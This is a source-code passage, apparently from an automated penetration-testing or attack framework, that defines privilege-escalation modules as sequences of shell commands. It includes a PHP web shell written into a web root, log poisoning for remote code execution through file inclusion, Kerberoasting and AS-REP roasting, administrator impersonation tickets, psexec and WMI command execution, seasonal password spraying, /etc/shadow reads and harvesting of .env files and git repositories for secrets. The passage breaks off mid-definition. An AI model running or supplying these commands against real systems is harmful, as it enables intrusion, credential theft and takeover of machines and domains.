        op("Redis Probe", "escalation_database_cred_exfil_redis.txt", [
            ("printf", "printf 'redis\\n' > {tmp}"),
            ("bash", "timeout 15 redis-cli -h '{db-host}' info server 2>&1 >> {tmp}"),
            cl("redis_version|NOAUTH"),
        ]),
        op("Redis Keys", "escalation_database_cred_exfil_rediskeys.txt", [
            ("printf", "printf 'keys\\n' > {tmp}"),
            ("bash", "timeout 15 redis-cli -h '{db-host}' keys '*' 2>&1 | head -40 >> {tmp}"),
            cl("^[A-Za-z0-9:_-]+$"),
        ]),
        op("Redis Modules", "escalation_database_cred_exfil_redismod.txt", [
            ("printf", "printf 'modules\\n' > {tmp}"),
            ("bash", "timeout 15 redis-cli -h '{db-host}' module list 2>&1 >> {tmp}"),
            cl("module|name"),
        ]),
        op("Port Fingerprint", "escalation_database_cred_exfil_ports.txt", [
            ("printf", "printf 'ports\\n' > {tmp}"),
            ("nmap", "nmap -Pn -sV -p 3306,5432,6379,1433,27017 '{db-host}' >> {tmp} 2>&1"),
            cl("open|mysql|postgres|redis"),
        ]),
    ])

cap("escalation.web-root-write", "WEB ROOT WRITE",
    "Convert web root write access into code execution",
    "R2", "low", URL + [{"key": "path", "type": "path", "required": False, "default": "/var/www/html"},
                        {"key": "shell", "type": "payload", "required": False}], [
        op("Root Writable", "escalation_web_root_write_writable.txt", [
            ("printf", "printf 'path=%s url=%s\\n' '{path}' '{url}' > {tmp}"),
            ("bash", "find '{path}' -maxdepth 2 -writable -type d 2>/dev/null >> {tmp}"),
            ("bash", "ls -la '{path}' 2>/dev/null | head -20 >> {tmp}"),
            cl("^/|^[d-]"),
        ]),
        op("Drop Shell", "escalation_web_root_write_drop.txt", [
            ("printf", "printf 'drop\\n' > {tmp}"),
            ("bash", "printf '<?php echo \"TS\"; system($_GET[\"c\"]); ?>\\n' > '{path}/ts_shell.php' 2>> {tmp}"),
            ("bash", "ls -la '{path}/ts_shell.php' >> {tmp} 2>&1"),
            cl("ts_shell"),
        ], success="ts_shell"),
        op("Shell Proof", "escalation_web_root_write_proof.txt", [
            ("printf", "printf 'proof\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 '{url}/ts_shell.php?c=id' >> {tmp} 2>&1"),
            cl("uid=|TS"),
        ], success="uid="),
        op("Upload Shell", "escalation_web_root_write_upload.txt", [
            ("printf", "printf 'upload\\n' > {tmp}"),
            ("bash", "curl -sk -i --max-time 25 -F 'file=@{payload};filename=shell.php' '{url}/upload' >> {tmp} 2>&1"),
            cl("HTTP|success|200"),
        ], hint="php"),
        op("Upload Probe", "escalation_web_root_write_uploadprobe.txt", [
            ("printf", "printf 'probe\\n' > {tmp}"),
            ("bash", "for p in upload uploads files; do printf '%s ' \"$p\"; curl -sk -o /dev/null -w '%{http_code}\\n' --max-time 8 '{url}/'$p; done >> {tmp} 2>&1"),
            cl("^[a-z]+ [0-9]{3}"),
        ]),
        op("Php Info", "escalation_web_root_write_phpinfo.txt", [
            ("printf", "printf 'info\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 '{url}/phpinfo.php' '{url}/info.php' >> {tmp} 2>&1"),
            cl("PHP Version|phpinfo"),
        ]),
        op("Put Write", "escalation_web_root_write_put.txt", [
            ("printf", "printf 'put\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 -X PUT -d 'TS' '{url}/ts_put.txt' -o /dev/null -w '%{http_code}\\n' >> {tmp} 2>&1"),
            cl("^20[0-9]"),
        ]),
        op("Methods", "escalation_web_root_write_methods.txt", [
            ("printf", "printf 'methods\\n' > {tmp}"),
            ("bash", "curl -sk -i -X OPTIONS --max-time 15 '{url}' >> {tmp} 2>&1"),
            cl("Allow|PUT|DELETE"),
        ]),
        op("Tech Fingerprint", "escalation_web_root_write_tech.txt", [
            ("printf", "printf 'tech\\n' > {tmp}"),
            ("bash", "curl -sk -D - -o /dev/null --max-time 15 '{url}' >> {tmp} 2>&1"),
            cl("server:|x-powered-by"),
        ]),
        op("Dir Discover", "escalation_web_root_write_dirs.txt", [
            ("printf", "printf 'dirs\\n' > {tmp}"),
            ("ffuf", "ffuf -u '{url}/FUZZ' -w {wl:dirs} -mc 200,301,302,403 -ac -s >> {tmp} 2>&1"),
            cl("^[A-Za-z0-9_.-]+"),
        ], timeout_class="crawl"),
        op("Upload Templates", "escalation_web_root_write_templates.txt", [
            ("printf", "printf 'tpl\\n' > {tmp}"),
            ("nuclei", "nuclei -u '{url}' -tags upload,exposure -silent -nc >> {tmp} 2>&1"),
            cl("upload|exposure|CVE-"),
        ], timeout_class="long"),
        op("Root Perms", "escalation_web_root_write_perms.txt", [
            ("printf", "printf 'perms\\n' > {tmp}"),
            ("bash", "stat -c '%a %U %G %n' '{path}' >> {tmp} 2>&1"),
            cl("^[0-7]{3,4} "),
        ]),
    ])

cap("escalation.log-poisoning", "LOG POISONING",
    "Poison logs and execute through LFI",
    "R2", "low", URL + [{"key": "log-path", "type": "path", "required": False, "default": "/var/log/apache2/access.log"},
                        {"key": "marker", "type": "text", "required": False, "default": "tsmark"}], [
        op("Marker Inject", "escalation_log_poisoning_inject.txt", [
            ("printf", "printf 'marker=%s\\n' '{marker}' > {tmp}"),
            ("bash", "curl -sk --max-time 15 -A '{marker}<?php system($_GET[\"c\"]); ?>' '{url}' >> {tmp} 2>&1"),
            cl("HTTP|tsmark"),
        ]),
        op("Marker Read", "escalation_log_poisoning_read.txt", [
            ("printf", "printf 'read\\n' > {tmp}"),
            ("bash", "grep -c '{marker}' '{log-path}' 2>/dev/null >> {tmp}"),
            ("bash", "grep '{marker}' '{log-path}' 2>/dev/null | tail -3 >> {tmp}"),
            cl("[0-9]|tsmark"),
        ], success="tsmark"),
        op("Log Perms", "escalation_log_poisoning_perms.txt", [
            ("printf", "printf 'perms\\n' > {tmp}"),
            ("bash", "ls -la '{log-path}' 2>/dev/null >> {tmp}"),
            ("bash", "ls -la /var/log/ 2>/dev/null | head -20 >> {tmp}"),
            cl("access.log|auth.log"),
        ]),
        op("Readable Logs", "escalation_log_poisoning_readable.txt", [
            ("printf", "printf 'readable\\n' > {tmp}"),
            ("bash", "find /var/log -maxdepth 2 -readable -type f 2>/dev/null | head -30 >> {tmp}"),
            cl("^/"),
        ]),
        op("Ua Poison", "escalation_log_poisoning_ua.txt", [
            ("printf", "printf 'ua\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 -A '<?php system($_GET[\"c\"]); ?>' '{url}' >> {tmp} 2>&1"),
            ("bash", "tail -3 '{log-path}' 2>/dev/null >> {tmp}"),
            cl("system\\(|<?php"),
        ]),
        op("Lfi Read", "escalation_log_poisoning_lfi.txt", [
            ("printf", "printf 'lfi\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 '{url}/?file=../../../../..{log-path}' >> {tmp} 2>&1"),
            ("bash", "curl -sk --max-time 15 '{url}/?page=../../../../..{log-path}' >> {tmp} 2>&1"),
            cl("tsmark|root:"),
        ]),
        op("Rce Confirm", "escalation_log_poisoning_rce.txt", [
            ("printf", "printf 'rce\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 '{url}/?file=../../../../..{log-path}&c=id' >> {tmp} 2>&1"),
            ("bash", "curl -sk --max-time 15 '{url}/?page=../../../../..{log-path}&c=id' >> {tmp} 2>&1"),
            cl("uid="),
        ], success="uid="),
        op("Auth Log", "escalation_log_poisoning_auth.txt", [
            ("printf", "printf 'auth\\n' > {tmp}"),
            ("bash", "ls -la /var/log/auth.log /var/log/secure 2>/dev/null >> {tmp}"),
            ("bash", "tail -5 /var/log/auth.log 2>/dev/null >> {tmp}"),
            cl("auth|sshd"),
        ]),
        op("Session Files", "escalation_log_poisoning_session.txt", [
            ("printf", "printf 'session\\n' > {tmp}"),
            ("bash", "ls -la /var/lib/php/sessions/ /tmp/sess_* 2>/dev/null | head -10 >> {tmp}"),
            cl("sess_"),
        ]),
        op("Writable Logs", "escalation_log_poisoning_writable.txt", [
            ("printf", "printf 'writable\\n' > {tmp}"),
            ("bash", "find /var/log -writable -type f 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Rotation Perms", "escalation_log_poisoning_rotate.txt", [
            ("printf", "printf 'rotate\\n' > {tmp}"),
            ("bash", "ls -la /etc/logrotate.conf /etc/logrotate.d/ 2>/dev/null >> {tmp}"),
            cl("logrotate"),
        ]),
        op("Proof Bundle", "escalation_log_poisoning_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "grep -h '{marker}' '{log-path}' 2>/dev/null | tail -3 > {artifacts}/poison_proof.txt"),
            ("bash", "cat {artifacts}/poison_proof.txt >> {tmp} 2>/dev/null"),
            cl("tsmark"),
        ], artifact=("{artifacts}/poison_proof.txt", "txt")),
    ])

cap("escalation.dns-zone-privilege", "DNS ZONE PRIVILEGE",
    "Abuse DNS zone transfer and resolver trust",
    "R1", "low", [{"key": "domain", "type": "domain", "required": True},
                  {"key": "dns-server", "type": "text", "required": False},
                  {"key": "ip", "type": "text", "required": False}], [
        op("Axfr Attempt", "escalation_dns_zone_privilege_axfr.txt", [
            ("printf", "printf 'domain=%s ns=%s\\n' '{domain}' '{dns-server}' > {tmp}"),
            ("bash", "dig AXFR '{domain}' @'{dns-server}' +noall +answer 2>&1 | head -60 >> {tmp}"),
            cl("IN\\s+A|IN\\s+TXT"),
        ], success="IN"),
        op("Ns Enum", "escalation_dns_zone_privilege_ns.txt", [
            ("printf", "printf 'ns\\n' > {tmp}"),
            ("bash", "dig +short NS '{domain}' 2>&1 >> {tmp}"),
            cl("\\."),
        ]),
        op("Soa Pull", "escalation_dns_zone_privilege_soa.txt", [
            ("printf", "printf 'soa\\n' > {tmp}"),
            ("bash", "dig +short SOA '{domain}' 2>&1 >> {tmp}"),
            cl("ns|hostmaster"),
        ]),
        op("Version Bind", "escalation_dns_zone_privilege_version.txt", [
            ("printf", "printf 'ver\\n' > {tmp}"),
            ("bash", "dig +short CHAOS TXT version.bind @'{dns-server}' 2>&1 >> {tmp}"),
            cl("\"|BIND"),
        ]),
        op("Mx Records", "escalation_dns_zone_privilege_mx.txt", [
            ("printf", "printf 'mx\\n' > {tmp}"),
            ("bash", "dig +short MX '{domain}' 2>&1 >> {tmp}"),
            cl("^[0-9]+ "),
        ]),
        op("Txt Records", "escalation_dns_zone_privilege_txt.txt", [
            ("printf", "printf 'txt\\n' > {tmp}"),
            ("bash", "dig +short TXT '{domain}' 2>&1 >> {tmp}"),
            cl("spf|verification|="),
        ]),
        op("Reverse Probe", "escalation_dns_zone_privilege_reverse.txt", [
            ("printf", "printf 'rev\\n' > {tmp}"),
            ("bash", "dig +short -x '{ip}' 2>&1 >> {tmp}"),
            cl("\\."),
        ]),
        op("Recursion Check", "escalation_dns_zone_privilege_recursion.txt", [
            ("printf", "printf 'rec\\n' > {tmp}"),
            ("bash", "dig +short google.com @'{dns-server}' 2>&1 | head -5 >> {tmp}"),
            cl("^[0-9]+\\."),
        ]),
        op("Zone Dump", "escalation_dns_zone_privilege_dump.txt", [
            ("printf", "printf 'dump\\n' > {tmp}"),
            ("bash", "for ns in $(dig +short NS '{domain}' 2>/dev/null); do echo \"try $ns\"; dig AXFR '{domain}' @\"$ns\" +noall +answer 2>&1 | head -20; done >> {tmp}"),
            cl("IN\\s"),
        ], timeout_class="crawl"),
        op("Resolv Conf", "escalation_dns_zone_privilege_resolv.txt", [
            ("printf", "printf 'resolv\\n' > {tmp}"),
            ("bash", "cat /etc/resolv.conf 2>/dev/null >> {tmp}"),
            cl("nameserver"),
        ]),
        op("Allow Transfer", "escalation_dns_zone_privilege_allow.txt", [
            ("printf", "printf 'allow\\n' > {tmp}"),
            ("bash", "grep -rE 'allow-transfer|allow-recursion' /etc/bind/ 2>/dev/null >> {tmp}"),
            cl("allow-"),
        ]),
        op("Zone Artifact", "escalation_dns_zone_privilege_artifact.txt", [
            ("printf", "printf 'artifact\\n' > {tmp}"),
            ("bash", "dig AXFR '{domain}' @'{dns-server}' +noall +answer 2>/dev/null > {artifacts}/zone.txt"),
            ("bash", "wc -l {artifacts}/zone.txt >> {tmp} 2>/dev/null"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/zone.txt", "txt")),
    ])

cap("escalation.git-repo-privilege", "GIT REPO PRIVILEGE",
    "Exploit exposed VCS and backup paths for secrets",
    "R1", "low", URL, [
        op("Git Head", "escalation_git_repo_privilege_head.txt", [
            ("printf", "printf 'url=%s\\n' '{url}' > {tmp}"),
            ("bash", "curl -sk --max-time 15 -o /dev/null -w '%{http_code}\\n' '{url}/.git/HEAD' >> {tmp} 2>&1"),
            ("bash", "curl -sk --max-time 15 '{url}/.git/HEAD' >> {tmp} 2>&1"),
            cl("^200|ref:"),
        ], success="ref:"),
        op("Git Config", "escalation_git_repo_privilege_config.txt", [
            ("printf", "printf 'config\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 '{url}/.git/config' >> {tmp} 2>&1"),
            cl("core|remote"),
        ]),
        op("Git Index", "escalation_git_repo_privilege_index.txt", [
            ("printf", "printf 'index\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 20 -o {artifacts}/git_index '{url}/.git/index' -w '%{http_code}\\n' >> {tmp} 2>&1"),
            ("bash", "strings {artifacts}/git_index 2>/dev/null | head -20 >> {tmp}"),
            cl("^200|^[A-Za-z0-9_.-]+\\.(php|js|env|json)"),
        ], artifact=("{artifacts}/git_index", "idx")),
        op("Svn Entry", "escalation_git_repo_privilege_svn.txt", [
            ("printf", "printf 'svn\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 -o /dev/null -w '%{http_code}\\n' '{url}/.svn/entries' >> {tmp} 2>&1"),
            cl("^200"),
        ]),
        op("Env File", "escalation_git_repo_privilege_env.txt", [
            ("printf", "printf 'env\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 '{url}/.env' >> {tmp} 2>&1"),
            cl("APP_|DB_|SECRET"),
        ], success="DB_"),
        op("Backup Zip", "escalation_git_repo_privilege_backup.txt", [
            ("printf", "printf 'backup\\n' > {tmp}"),
            ("bash", "for f in backup.zip backup.tar.gz db.sql site.zip; do printf '%s ' \"$f\"; curl -sk -o /dev/null -w '%{http_code}\\n' --max-time 10 '{url}/'$f; done >> {tmp} 2>&1"),
            cl("^[a-z0-9._]+ 200"),
        ]),
        op("Git Logs", "escalation_git_repo_privilege_logs.txt", [
            ("printf", "printf 'logs\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 '{url}/.git/logs/HEAD' >> {tmp} 2>&1"),
            cl("commit|clone"),
        ]),
        op("Packed Refs", "escalation_git_repo_privilege_refs.txt", [
            ("printf", "printf 'refs\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 '{url}/.git/packed-refs' >> {tmp} 2>&1"),
            cl("refs/"),
        ]),
        op("Composer Json", "escalation_git_repo_privilege_composer.txt", [
            ("printf", "printf 'composer\\n' > {tmp}"),
            ("bash", "curl -sk --max-time 15 '{url}/composer.json' >> {tmp} 2>&1"),
            cl("require|name"),
        ]),
        op("Dump Repo", "escalation_git_repo_privilege_dump.txt", [
            ("printf", "printf 'dump\\n' > {tmp}"),
            ("bash", "timeout 120 git-dumper '{url}/.git' {artifacts}/gitsrc 2>&1 | tail -5 >> {tmp}"),
            ("bash", "find {artifacts}/gitsrc -type f 2>/dev/null | wc -l >> {tmp}"),
            cl("files|^[0-9]"),
        ], timeout_class="long"),
        op("Local Secrets", "escalation_git_repo_privilege_secrets.txt", [
            ("printf", "printf 'secrets\\n' > {tmp}"),
            ("bash", "grep -rhiE 'pass|secret|key|token' {artifacts}/gitsrc 2>/dev/null | head -30 >> {tmp}"),
            cl("pass|secret|key"),
        ]),
        op("Exposure Templates", "escalation_git_repo_privilege_templates.txt", [
            ("printf", "printf 'tpl\\n' > {tmp}"),
            ("nuclei", "nuclei -u '{url}' -tags exposure,git -silent -nc >> {tmp} 2>&1"),
            cl("exposure|git"),
        ], timeout_class="long"),
    ])

cap("escalation.kerberos-privilege", "KERBEROS PRIVILEGE",
    "Roast and replay Kerberos material for escalation",
    "R2", "medium", RHOST_CRED + [{"key": "domain", "type": "domain", "required": False}], [
        op("Port Probe", "escalation_kerberos_privilege_port.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -p 88,464,389,636 '{rhost}' >> {tmp} 2>&1"),
            cl("open"),
        ]),
        op("Spn Enum", "escalation_kerberos_privilege_spn.txt", [
            seed_r(),
            ("GetUserSPNs.py", "timeout 90 GetUserSPNs.py '{domain}/{username}:{password}' -dc-ip '{rhost}' -request >> {tmp} 2>&1"),
            cl("SPN|ServicePrincipalName"),
        ], timeout_class="long"),
        op("Asrep Roast", "escalation_kerberos_privilege_asrep.txt", [
            seed_r(),
            ("GetNPUsers.py", "timeout 90 GetNPUsers.py '{domain}/' -usersfile {wl:users} -dc-ip '{rhost}' -no-pass >> {tmp} 2>&1"),
            cl("\\$krb5asrep"),
        ], success="krb5asrep", timeout_class="long"),
        op("Tgt Request", "escalation_kerberos_privilege_tgt.txt", [
            seed_r(),
            ("getTGT.py", "timeout 60 getTGT.py '{domain}/{username}:{password}' -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("Saving|ccache"),
        ], timeout_class="long"),
        op("Kerberos Auth", "escalation_kerberos_privilege_auth.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -k >> {tmp} 2>&1"),
            cl("SUCCESS|Pwn3d"),
        ]),
        op("User Enum", "escalation_kerberos_privilege_users.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --users >> {tmp} 2>&1"),
            cl("USERNAME|SUCCESS"),
        ]),
        op("Delegation", "escalation_kerberos_privilege_deleg.txt", [
            seed_r(),
            ("findDelegation.py", "timeout 90 findDelegation.py '{domain}/{username}:{password}' -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("Unconstrained|Constrained|RBCD"),
        ], timeout_class="long"),
        op("Spn Ticket", "escalation_kerberos_privilege_ticket.txt", [
            seed_r(),
            ("getST.py", "timeout 90 getST.py -spn 'cifs/{rhost}' -impersonate administrator '{domain}/{username}:{password}' -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("Saving|ccache"),
        ], timeout_class="long"),
        op("Domain Sid", "escalation_kerberos_privilege_sid.txt", [
            seed_r(),
            ("rpcclient", "timeout 40 rpcclient '{rhost}' -U '{username}%{password}' -c 'lsaquery' >> {tmp} 2>&1"),
            cl("S-1-5-21"),
        ]),
        op("Krb5 Conf", "escalation_kerberos_privilege_conf.txt", [
            seed_r(),
            ("bash", "cat /etc/krb5.conf 2>/dev/null >> {tmp}"),
            cl("default_realm|kdc"),
        ]),
        op("Srv Lookup", "escalation_kerberos_privilege_srv.txt", [
            seed_r(),
            ("bash", "dig +short SRV _kerberos._tcp.'{domain}' 2>&1 >> {tmp}"),
            cl("88"),
        ]),
        op("Kpasswd", "escalation_kerberos_privilege_kpasswd.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -p 464 '{rhost}' >> {tmp} 2>&1"),
            cl("open|kpasswd"),
        ]),
    ])

cap("escalation.privilege-audit", "PRIVILEGE AUDIT",
    "Consolidated local privilege posture snapshot",
    "R0", "silent", LOCAL, [
        op("Identity", "escalation_privilege_audit_identity.txt", [
            seed_l(),
            ("bash", "id >> {tmp}"),
            ("bash", "uname -a >> {tmp}"),
            ("bash", "cat /etc/os-release 2>/dev/null | head -3 >> {tmp}"),
            cl("uid=|Linux|PRETTY"),
        ]),
        op("Suid Snapshot", "escalation_privilege_audit_suid.txt", [
            seed_l(),
            ("bash", "find / -xdev -perm -4000 -type f 2>/dev/null | head -60 >> {tmp}"),
            cl("^/"),
        ], timeout_class="crawl"),
        op("Cap Snapshot", "escalation_privilege_audit_caps.txt", [
            seed_l(),
            ("bash", "getcap -r / 2>/dev/null | head -40 >> {tmp}"),
            cl("cap_"),
        ], timeout_class="crawl"),
        op("Sudo Snapshot", "escalation_privilege_audit_sudo.txt", [
            seed_l(),
            ("bash", "sudo -n -l 2>&1 >> {tmp}"),
            cl("NOPASSWD|may run"),
        ]),
        op("Cron Snapshot", "escalation_privilege_audit_cron.txt", [
            seed_l(),
            ("bash", "crontab -l 2>&1 >> {tmp}"),
            ("bash", "ls -la /etc/cron.d/ 2>/dev/null >> {tmp}"),
            cl("^[^#]|cron"),
        ]),
        op("Writable Snapshot", "escalation_privilege_audit_writable.txt", [
            seed_l(),
            ("bash", "find /etc /opt /usr/local -maxdepth 3 -writable 2>/dev/null | head -40 >> {tmp}"),
            cl("^/"),
        ]),
        op("Group Snapshot", "escalation_privilege_audit_groups.txt", [
            seed_l(),
            ("bash", "id -nG 2>/dev/null >> {tmp}"),
            ("bash", "grep -E 'sudo|docker|lxd|disk|adm' /etc/group 2>/dev/null >> {tmp}"),
            cl("sudo|docker|lxd|disk|adm"),
        ]),
        op("Shadow Check", "escalation_privilege_audit_shadow.txt", [
            seed_l(),
            ("bash", "head -3 /etc/shadow 2>/dev/null >> {tmp}"),
            ("bash", "stat -c '%a %U %n' /etc/shadow 2>/dev/null >> {tmp}"),
            cl("\\$|^[0-7]{3,4} "),
        ]),
        op("Docker Check", "escalation_privilege_audit_docker.txt", [
            seed_l(),
            ("bash", "ls -la /var/run/docker.sock 2>/dev/null >> {tmp}"),
            ("bash", "docker ps 2>&1 | head -5 >> {tmp}"),
            cl("docker|CONTAINER"),
        ]),
        op("Root Processes", "escalation_privilege_audit_procs.txt", [
            seed_l(),
            ("bash", "ps aux | awk '$1==\"root\"' | head -25 >> {tmp}"),
            cl("^root"),
        ]),
        op("Listeners", "escalation_privilege_audit_listeners.txt", [
            seed_l(),
            ("bash", "ss -tulnp 2>/dev/null >> {tmp}"),
            cl("LISTEN"),
        ]),
        op("Audit Bundle", "escalation_privilege_audit_bundle.txt", [
            seed_l(),
            ("bash", "{ id; uname -a; sudo -n -l 2>&1; getcap -r / 2>/dev/null; } > {artifacts}/audit.txt 2>/dev/null"),
            ("bash", "wc -l {artifacts}/audit.txt >> {tmp}"),
            ("bash", "sha256sum {artifacts}/audit.txt >> {tmp}"),
            cl("^[0-9]|^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/audit.txt", "txt")),
    ])

cap("escalation.remote-code-exec", "REMOTE CODE EXEC",
    "Convert credentials into remote command execution",
    "R3", "medium", RHOST_CRED + [{"key": "domain", "type": "domain", "required": False}], [
        op("Smb Exec", "escalation_remote_code_exec_smb.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'whoami && hostname' >> {tmp} 2>&1"),
            cl("nt authority|SUCCESS|\\\\"),
        ], success="SUCCESS"),
        op("Wmi Exec", "escalation_remote_code_exec_wmi.txt", [
            seed_r(),
            ("wmiexec.py", "timeout 90 wmiexec.py '{username}':'{password}'@'{rhost}' 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|uid"),
        ], timeout_class="long"),
        op("Atexec", "escalation_remote_code_exec_atexec.txt", [
            seed_r(),
            ("atexec.py", "timeout 90 atexec.py '{username}':'{password}'@'{rhost}' 'whoami' >> {tmp} 2>&1"),
            cl("nt authority"),
        ], timeout_class="long"),
        op("Dcom Exec", "escalation_remote_code_exec_dcom.txt", [
            seed_r(),
            ("dcomexec.py", "timeout 90 dcomexec.py '{username}':'{password}'@'{rhost}' 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|uid"),
        ], timeout_class="long"),
        op("Psexec", "escalation_remote_code_exec_psexec.txt", [
            seed_r(),
            ("psexec.py", "timeout 90 psexec.py '{username}':'{password}'@'{rhost}' 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|SYSTEM"),
        ], timeout_class="long"),
        op("Winrm", "escalation_remote_code_exec_winrm.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -p '{password}' -x 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|SUCCESS"),
        ]),
        op("Mssql", "escalation_remote_code_exec_mssql.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -x 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|SUCCESS"),
        ]),
        op("Ssh Exec", "escalation_remote_code_exec_ssh.txt", [
            seed_r(),
            ("bash", "timeout 20 sshpass -p '{password}' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=10 '{username}@{rhost}' 'id' >> {tmp} 2>&1"),
            cl("uid="),
        ], success="uid="),
        op("Admin Check", "escalation_remote_code_exec_admin.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("Pwn3d|SUCCESS"),
        ], success="Pwn3d"),
        op("Domain Users", "escalation_remote_code_exec_users.txt", [
            seed_r(),
            ("GetADUsers.py", "timeout 90 GetADUsers.py '{domain}/{username}:{password}' -dc-ip '{rhost}' -all >> {tmp} 2>&1"),
            cl("Name|mail"),
        ], timeout_class="long"),
        op("Share Prep", "escalation_remote_code_exec_share.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --shares >> {tmp} 2>&1"),
            cl("WRITE"),
        ]),
        op("Exec Verify", "escalation_remote_code_exec_verify.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'ipconfig | findstr IPv4' >> {tmp} 2>&1"),
            cl("IPv4|SUCCESS"),
        ]),
    ])

cap("escalation.credential-spray", "CREDENTIAL SPRAY",
    "Spray known credentials and map valid accounts",
    "R2", "screaming", [{"key": "rhost", "type": "target", "required": True},
                        {"key": "username", "type": "username", "required": False},
                        {"key": "password", "type": "password", "required": False},
                        {"key": "domain", "type": "domain", "required": False}], [
        op("Smb Spray", "escalation_credential_spray_smb.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u {wl:users} -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("\\[\\+\\]|SUCCESS"),
        ], success="SUCCESS", timeout_class="long"),
        op("Password Spray", "escalation_credential_spray_password.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p {wl:passwords} --continue-on-success >> {tmp} 2>&1"),
            cl("\\[\\+\\]|SUCCESS"),
        ], timeout_class="long"),
        op("User As Pass", "escalation_credential_spray_useraspass.txt", [
            seed_r(),
            ("bash", "while read -r u; do nxc smb '{rhost}' -u \"$u\" -p \"$u\" 2>/dev/null | grep -i success && echo \"valid $u\"; done < {wl:users} >> {tmp}"),
            cl("valid|SUCCESS"),
        ], timeout_class="long"),
        op("Season Spray", "escalation_credential_spray_season.txt", [
            seed_r(),
            ("bash", "y=$(date +%Y); for p in \"Spring${y}!\" \"Summer${y}!\" \"Autumn${y}!\" \"Winter${y}!\" \"Welcome1\" \"Password123!\"; do nxc smb '{rhost}' -u '{username}' -p \"$p\" 2>/dev/null | grep -i success && echo \"hit $p\"; done >> {tmp}"),
            cl("hit|SUCCESS"),
        ], timeout_class="long"),
        op("Ldap Spray", "escalation_credential_spray_ldap.txt", [
            seed_r(),
            ("nxc", "nxc ldap '{rhost}' -u {wl:users} -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("SUCCESS"),
        ], timeout_class="long"),
        op("Winrm Spray", "escalation_credential_spray_winrm.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u {wl:users} -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("SUCCESS"),
        ], timeout_class="long"),
        op("No Lockout", "escalation_credential_spray_lockout.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --pass-pol >> {tmp} 2>&1"),
            cl("Lockout|Threshold"),
        ]),
        op("User Enum", "escalation_credential_spray_users.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --users >> {tmp} 2>&1"),
            cl("USERNAME|SUCCESS"),
        ]),
        op("Rid Brute", "escalation_credential_spray_rid.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --rid-brute 4000 >> {tmp} 2>&1"),
            cl("SidTypeUser"),
        ], timeout_class="long"),
        op("Spray Summary", "escalation_credential_spray_summary.txt", [
            seed_r(),
            ("bash", "grep -ciE 'success|\\[\\+\\]' {outdir}/escalation_credential_spray_*.txt 2>/dev/null | awk -F: '{s+=$2} END {print \"valid_hits \"s+0}' >> {tmp}"),
            cl("valid_hits"),
        ]),
        op("Spray Artifact", "escalation_credential_spray_artifact.txt", [
            seed_r(),
            ("bash", "cat {outdir}/escalation_credential_spray_*.txt 2>/dev/null | grep -iE 'success|\\[\\+\\]' | sort -u > {artifacts}/valid_creds.txt"),
            ("bash", "cat {artifacts}/valid_creds.txt >> {tmp} 2>/dev/null"),
            cl("SUCCESS|\\[\\+\\]"),
        ], artifact=("{artifacts}/valid_creds.txt", "txt")),
    ])

cap("escalation.adcs-abuse", "ADCS ABUSE",
    "Enumerate and abuse AD certificate services",
    "R3", "medium", RHOST_CRED + [{"key": "domain", "type": "domain", "required": False}], [
        op("Ca Discovery", "escalation_adcs_abuse_discovery.txt", [
            seed_r(),
            ("certipy", "timeout 90 certipy find -u '{username}@{domain}' -p '{password}' -dc-ip '{rhost}' -stdout >> {tmp} 2>&1"),
            cl("CA Name|Template"),
        ], timeout_class="long"),
        op("Vulnerable Templates", "escalation_adcs_abuse_templates.txt", [
            seed_r(),
            ("certipy", "timeout 90 certipy find -u '{username}@{domain}' -p '{password}' -dc-ip '{rhost}' -vulnerable -stdout >> {tmp} 2>&1"),
            cl("ESC[0-9]|Vulnerable"),
        ], success="ESC", timeout_class="long"),
        op("Enroll Request", "escalation_adcs_abuse_enroll.txt", [
            seed_r(),
